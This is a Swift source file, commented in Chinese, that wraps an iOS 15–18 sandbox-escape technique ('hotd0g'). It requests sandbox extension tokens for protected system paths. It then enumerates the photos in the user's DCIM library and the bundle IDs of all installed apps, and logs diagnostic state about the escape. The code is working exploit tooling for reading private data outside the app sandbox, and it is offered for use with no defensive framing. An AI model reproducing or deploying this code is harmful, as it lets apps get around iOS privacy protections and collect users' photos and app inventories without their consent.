import Foundation

/// HotdogAccess —— iOS 15–18 的沙盒逃逸入口（hotd0g，GPL-3.0，作者 Simon Münch）。
/// 拿到 /private/var/mobile/Containers 与 .../Media 的沙盒扩展令牌后，
/// 普通 FileManager 就能读这些目录（不需要内核漏洞、不需要越权签名）。
enum HotdogAccess {
    private static var handles: [Int64] = []
    private static let lock = NSLock()
    private static var grantedRoots = Set<String>()

    static var isAvailable: Bool {
        let ok = wq_hotdog_available()
        // HOTDOG_DIAG: 记录 XPC 可用性 + 令牌返回码，便于定位 -2/-4
        if !ok {
            var secs: TimeInterval = 0
            var detail: NSString? = nil
            let st = wq_hotdog_probe_service(&secs, &detail)
            let code = wq_hotdog_token("/private/var/mobile/Media/DCIM")
            diagLine("diag: hotdog unavailable, token code=\(code) state=\(st.rawValue) secs=\(Int(secs*1000))ms detail=\(detail ?? "-") carrier=\(wq_hotdog_has_carrier()) entitled=\(wq_hotdog_entitled()) status=\(wq_hotdog_status() ?? "-") identity=[\(wq_hotdog_identity_info() ?? "-")]")
        }
        return ok
    }

    /// 申请某个路径的访问权（内部会缓存已授权的根目录）
    @discardableResult
    static func grant(_ path: String) -> Bool {
        lock.lock(); defer { lock.unlock() }
        if grantedRoots.contains(path) { return true }
        guard wq_hotdog_supports(path) else { return false }
        let h = wq_hotdog_token(path)
        if h >= 0 {
            handles.append(h)
            grantedRoots.insert(path)
            return true
        }
        diagLine("diag: hotdog token fail path=\(path) code=\(h)")
        return false
    }

    /// 列出 Media/DCIM 下的图片（相册通道）
    static func listImages(limit: Int = 40) -> [URL] {
        let root = "/private/var/mobile/Media/DCIM"
        guard grant(root) else { return [] }
        var out: [URL] = []
        let exts: Set<String> = ["jpg", "jpeg", "png", "heic", "heif"]
        let fm = FileManager.default
        guard let en = fm.enumerator(at: URL(fileURLWithPath: root),
                                     includingPropertiesForKeys: [.isRegularFileKey],
                                     options: [.skipsHiddenFiles]) else { return [] }
        for case let url as URL in en {
            if out.count >= limit { break }
            if exts.contains(url.pathExtension.lowercased()) { out.append(url) }
        }
        diagLine("diag: hotdog images=\(out.count)")
        return out
    }

    /// 枚举已安装应用的 bundle id（读 Containers/Data/Application/*/.com.apple...metadata.plist）
    static func installedBundleIDs(limit: Int = 400) -> [String] {
        let root = "/private/var/mobile/Containers/Data/Application"
        guard grant(root) else { return [] }
        var ids: [String] = []
        var seen = Set<String>()
        let fm = FileManager.default
        guard let dirs = try? fm.contentsOfDirectory(atPath: root) else { return [] }
        for d in dirs.prefix(limit) {
            let meta = root + "/" + d + "/.com.apple.mobile_container_manager.metadata.plist"
            guard let data = fm.contents(atPath: meta),
                  let plist = try? PropertyListSerialization.propertyList(from: data, options: [], format: nil) as? [String: Any],
                  let bid = plist["MCMMetadataIdentifier"] as? String, !bid.isEmpty else { continue }
            if seen.insert(bid).inserted { ids.append(bid) }
        }
        diagLine("diag: hotdog apps=\(ids.count)")
        return ids
    }
}
